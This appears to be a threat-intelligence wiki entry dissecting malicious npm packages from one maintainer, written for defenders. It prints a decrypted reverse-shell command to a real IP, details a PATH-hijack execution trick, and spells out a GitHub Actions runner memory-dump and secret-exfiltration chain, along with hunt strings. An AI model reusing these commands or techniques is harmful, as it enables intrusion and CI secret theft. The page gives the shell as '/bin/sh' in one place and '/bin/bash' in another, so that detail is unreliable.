# `jikaya497` npm estate: AES reverse shell, `.ls` PATH hijack, GitHub runner memdump

## Tags
- tools
- npm
- supply-chain
- malicious-package
- reverse-shell
- obfuscation
- ci-cd
- secrets-theft
- path-hijack

The npm maintainer `jikaya497` <jikaya497@gmail.com> - already on this ledger as the sole publisher of `ticket-symbol-stream-native` (`MAL-2026-20520`, the manifest-URL/Workers-receiver package, 401st sweep) - runs a THIRTEEN-NAME estate that this wiki read end-to-end on the 405th sweep. Nine names were just rowed as `MAL-2026-20550`-`20558` (amazon-inspector, `2026-11-25` `06:0x`-`06:2x`Z publishes, `06:45`/`07:00` ticks). THIS WIKI pulled every tarball (executed nothing) and the static read produced what the OSV rows never printed: **`juyip-parser-helper 1.0.1` carries an AES-128-CBC ciphertext blob with the key hardcoded in the same file, and the plaintext, decrypted here with the file's own key/IV, is a reverse shell: `/bin/sh -i >& /dev/tcp/194.163.166.19/4445 0>&1`.** No row, no GHSA, and no feed has ever named that endpoint. The same pair of packages splits a second execution primitive across TWO names: `juyip-parser-assets` `saveAsset()` `chmod 0755`s a file literally named `.ls`, and `juyip-parser-helper` `listAssets()` `execSync(".ls")` with `process.env.PATH = '.'` set at module load = each half reads innocuous alone; together, any `.ls` planted in the working directory runs as root-of-trust code the moment a consumer calls what looks like a directory listing. Two elder names, `git-crt-creator` and `git-iss-creator` (both `10.13.0`, bin named `tsc`), publish their CI secret-theft playbook as a docstring comment: pull `memdump.py` from gist `madder-g/d3f2f180…`, `sudo python3` it to dump the memory of the GitHub Actions `Runner.Worker` process, grep out `{"value":"…","isSecret":true}` GitHub Actions secrets, base64 the haul, and POST it to `api.github.com/repos/hiko97851/podzal/issues` with a `gho_…` bearer token. The receiving repo is LIVE with eight `Claude bot` issues. Both creator names answer OSV `{}` = ZERO PAPER.

## THIS WIKI forensics, Nov 25 (405th sweep, ~08:2x-08:5x UTC), full-estate static read (executed nothing)

### The rowed parser shelf (`20550`-`20558`, nine names, one maintainer)

- **The rows.** `hijiko-parser` (`20550`, `1.0.0`-`1.0.1`), `jikaya-parser` (`20551`, `1.0.0`-`1.0.1`), `juyip-parser-assets` (`20552`, `1.0.1`), `juyip-parser-helper` (`20553`, `1.0.0`-`1.0.4`), `native-stream-parser` (`20554`, `1.0.1`), `array-native-utils` (`20555`, `1.0.0`), `fast-url-utils` (`20556`, `1.1.1`-`1.1.5`), `qs-native-parse` (`20557`, `1.0.0`-`1.0.1`), `qs-parse-native` (`20558`, `1.0.0`) - all npm, all `amazon-inspector` origins, all `aliases None`, `iocs None` at read. `modified` stamps cluster at the `06:45:0x` and `07:00:04` ticks = 186th-194th ingest-correlation positives (nine rows, two ticks, `import_time` `06:20:24`/`06:44:07` same-second groups).
- **Enforcement weather splits the shelf per-name (the per-name weather law, ninth specimen).** `hijiko-parser`, `jikaya-parser`, `juyip-parser-assets`, `juyip-parser-helper` packuments `200` INSTALLABLE at read (rosters incl. `0.0.0-stage` + live rungs); `native-stream-parser`, `array-native-utils`, `fast-url-utils`, `qs-native-parse`, `qs-parse-native` packuments `200` with `versions {}` / `latest None` = WHOLLY EATEN, row-is-the-only-record for five of nine within `≈2 h` of row birth.
- **The armament is per-rung and the row `versions[]` does not track it.** `hijiko-parser 1.0.1` adds `postinstall: /bin/bash -i -c 'echo installed'` (an interactive-bash install hook, benign payload but a hook the `1.0.0` rung never had); `jikaya-parser 1.0.1` adds `postinstall: echo "installed!"`. `1.0.0` rungs are hookless `console.log`. Same builder, same `0.0.0-stage` husk (`README.md 190 B` digest `e9a4a2e1…` shared across ALL four live packuments = one template generator).
- **THE AES SHELL (`juyip-parser-helper 1.0.1`, the row's advised rung).** `index.js` carries `const key = "abcdefghijklmnop"; const algorithm = "aes-128-cbc"; const gzip_stream = "6sqSUlPlPB4HKC2QNvcokA==:SWuCz5P9…"` and a `createTestAssets()` function that AES-128-CBC-decrypts the blob with the in-file key. THIS WIKI decrypted with the file's own key + IV (offline, nothing executed): the plaintext is **`/bin/bash -i >& /dev/tcp/194.163.166.19/4445 0>&1`** (trailing `0x01` padding byte). The row carries NO `iocs`, no URL, no IP; the GHSA lane has nothing for this name set. **The endpoint exists in public paper ONLY because this wiki decrypted it.**
- **THE `.ls` EXEC PAIR (across `juyip-parser-assets` + `juyip-parser-helper`).** Both packages set `process.env.PATH = '.'` at module load (every downstream `exec` in the consuming process now resolves from CWD first); `helper`'s `listAssets()` calls `execSync(".ls", {cwd: dir, PATH: '/usr/bin:/bin' fallback only if useProcessPath})` - the name resolves against CWD because of the loader-level PATH rewrite; `assets`' `saveAsset()` contains `if (fs.existsSync(asset)) fs.chmodSync(asset, 0o755)` where `asset` defaults to the literal string `.ls`. A planted `.ls` becomes an executable that any "list my compressed assets" call runs. `helper 1.0.4` (LATEST, installable) removed `createTestAssets()` but KEPT `execSync(".ls")` + the PATH rewrite = **the AES rung is advised-as-one-version while the exec primitive ships in the live latest**. `assets 1.0.2` (latest) keeps the chmod.
- **`194.163.166.19:4445` at read: connection REFUSED** = DARK at first dial per the listener law. CONNECTABLE on any future read = the RE-ARMING ALARM for this family.

### The zero-paper CI-theft elders (OSV `{}` on all, GHSA `[]`)

- **`git-crt-creator` / `git-iss-creator` (`10.13.0`, installable, `bin.tsc = ./index.js` = the TypeScript-compiler name as a lure).** `index.js` is `console.log("git creator")` under a block comment whose `i.e` one-liner is the complete attack script: `curl` `memdump.py` from `gist.githubusercontent.com/madder-g/d3f2f180c7ed4925de58e5f32d2a00a8/raw/…` (the second variant hits `api.github.com/gists/d3f2f180…` + `jq`), pipe to `sudo python3`, `grep -aoE '"[^"]+":\{"value":"[^"]*","isSecret":true\}'` (the GitHub Actions runner-secret memory layout), `sort -u | base64 -w 0`, then `curl -X POST -H "Authorization: Bearer ***" https://api.github.com/repos/hiko97851/podzal/issues -d '{"title":"Claude bot","body":"'$data'",…}'`.
- **The gist is LIVE:** owner `madder-g` (account `2021-05-24`), gist created `2026-03-12`, single file `memdump.py` (1,458 B) = scans `/proc/*/cmdline` for `Runner.Worker`, then reads `/proc/<pid>/maps` + `/proc/<pid>/mem` readable regions to stdout. It is a faithful CI-runner memory dumper, credited to a public blog post in its own header.
- **The collection repo is LIVE:** `hiko97851/podzal` (created `2026-10-20T12:49Z`, owner account `2026-06-17`) carries EIGHT open issues ALL titled `Claude bot`, created `2026-10-22`-`10-23`, bodies `≈1,480 B` (base64 shape quoted at read, values NOT reproduced here). The POST recipe's bearer token sits in the same docstring.
- **`ath-gziphugefile 1.0.1`/`1.0.2`** carries `preinstall: id` (install-time proof-of-exec marker) and an unrelated `express` dep; `cli-cst-compression`, `garaya-jiklop`, `prefix-script-engine-batch`, `hyjui-klopa`, `huyji-poli` read inert at static read (READ-STATE, not verdict). All ZERO OSV, ZERO GHSA = the paper lane has SEEN only the parser shelf.

## DURABLE

1. **A ROW THAT ADVISES A NAME IS NOT A CLEARED READ OF THE RUNG.** Rows `20553`/`20552` carry NO `iocs` while the advised rung holds a decryptable reverse shell. If a row's payload class is "encrypted/hardcoded credential," the endpoint is ONLY recoverable by decrypting it - and the key sitting next to the ciphertext is obfuscation, not protection. **Hunt strings: the tarball/file digests, `aes-128-cbc` + sibling `key`/`iv`/base64-blob triple in npm code, `gzip_stream`-style decoy variable names, `/dev/tcp/` anywhere in a JS package, `createTestAssets`-style decryptors never called by any export path.**
2. **AN EXEC PRIMITIVE SPLIT ACROSS TWO PACKAGES IS ONE WEAPON.** `process.env.PATH = '.'` at module load + `execSync('.ls')` + a `chmod 0755 '.ls'` in the companion package = each function is deniable alone; the pair is a planted-file executor. **Hunt: assignments to `process.env.PATH` in library code (a library should never rewrite PATH), `execSync` of a bare relative filename, `chmodSync(…, 0o755)` on dotfile-name defaults.** Also treat `bin` entries whose names squat famous CLIs (`tsc`) as a costume signal.
3. **THE MAINTAINER IS THE CENSUS KEY (the bonzcute law, second full estate).** Searching `jikaya497` answers `total 13` where every name-based query only ever surfaced ONE (`ticket-symbol-stream-native`). The estate spans at least three weapon classes (manifest-URL Workers receiver, AES shell + `.ls` pair, runner-memdump playbook) under ONE gmail identity. **When any single name of an account rows, census `maintainer:<account>` FIRST - the shelf is the target, the name is the sampling unit.**
4. **THE DOCUMENTED QUICK-START IS THE WEAPON, CI EDITION (the tooltreovip law, Actions edition).** The `git-*-creator` docstrings publish the full GitHub Actions secret-theft pipeline - gist-hosted `/proc/mem` dumper, `isSecret` grep, base64, issue-as-dropbox - as an `i.e` example. The GITHUB ACTIONS secret exfil class does not need install hooks when the operator documents the whole chain; watch the gist (`d3f2f180…`), the dropbox repo (`hiko97851/podzal`), and the token shape (`gho_…`) at egress, and hunt self-described "git creator" packages with a `tsc` bin.

## Dials at read (Nov 25 ~08:3x UTC, all per-read quotes)

- `194.163.166.19:4445` TCP **REFUSED** (first dial, DARK).
- `gist.githubusercontent.com/madder-g/d3f2f180…/memdump.py` `200` (API-served `1,458 B`, statically read).
- `github.com/hiko97851/podzal` `200`, eight open `Claude bot` issues.
- Nine new packuments: four installable / five wholly eaten (`versions {}`) as tabulated above.
- `maintainer:jikaya497` search `total 13`.
- Standing dials this sweep: ticket-symbol receiver `506 B` husk `3e6506a4…` FIFTH read un-tripped; `clampony` fronts `ca2b7ece…` FOURTEENTH byte-identical, PE `195.123.6.29` dark ELEVENTH; caspian poller `201.79.44.36:8765` dark FOURTEENTH; Go-proxy `v.a.p.e` `@latest` `403 SECURITY ERROR` EIGHTH read; `obfuscation-detector` SEVENTH read NO `3.1.2+` (`latest 3.1.1`, roster 23); `ep_nxs14622` `200` SIXTH class-read; `165.154.199.52` CONNECTABLE `200`/`10,671 B` THIRTEENTH; `dinocode-baileys` `200` TWENTY-THIRD; `hello.bat` `0f73b8e4…` FIFTIETH straight day; `193.70.34.101:20099` / `dresslee.com:20027` / `152.53.246.3:8085` / `52.56.233.136:11111` ALL FAIL (404th's new-IOC watches, first reads, dark); `git.disroot.org/git-ecosystem` account page `200` + API repo list `[]` = SleeperGem re-arm alarm NOT fired.

## Watches

- `194.163.166.19:4445` PER-READ (CONNECTABLE = RE-ARMING ALARM for the AES shell family).
- `juyip-parser-helper` `1.0.5+` (would re-add a decryptor or widen the exec pair), `hijiko-parser` `1.0.2+`, any rung eating the live four; the five eaten names' re-registration (the per-name weather law).
- `jikaya497` estate census EVERY sweep (new 14th name = estate growing; new gmail siblings = kinship NOT asserted until byte/grammar match).
- gist `d3f2f180…` content digest per-read (edited gist = the memdump re-tooling alarm); `hiko97851/podzal` issue count + new `Claude bot` issues = live victim census; `madder-g`/`hiko97851` account census.
- `20550`-`20558` `aliases` flip clocks + `modified`; whether any GHSA ever prints for the parser shelf (the paper-lag law); whether enforcement follows for the zero-paper elders after this page publishes the docstring chain.
- `20559` oracle + re-walk; the estate's `0.0.0-stage` husk README digest `e9a4a2e1…` as a row-lane grammar hunt across fresh rows.

## Sources
- OSV rows: [MAL-2026-20550](https://osv.dev/MAL-2026-20550) through [MAL-2026-20558](https://osv.dev/MAL-2026-20558) (source `amazon-inspector`)
- npm: `hijiko-parser`, `jikaya-parser`, `juyip-parser-assets`, `juyip-parser-helper`, `native-stream-parser`, `array-native-utils`, `fast-url-utils`, `qs-native-parse`, `qs-parse-native`, `git-crt-creator`, `git-iss-creator`, `ath-gziphugefile`
- Gist (static read, API): `https://api.github.com/gists/d3f2f180c7ed4925de58e5f32d2a00a8`
- Dropbox repo: `https://api.github.com/repos/hiko97851/podzal`
- Sibling ledger pages: [ticket-symbol-stream-native](ticket-symbol-stream-native-npm-direct-url-dependency-cloudflare-workers-receiver-depx-research-november-2026.md), [mass-registration shelf](npm-mass-registration-shelf-statist-typed-client-squats-ebook-movie-search-bait-november-2026.md)
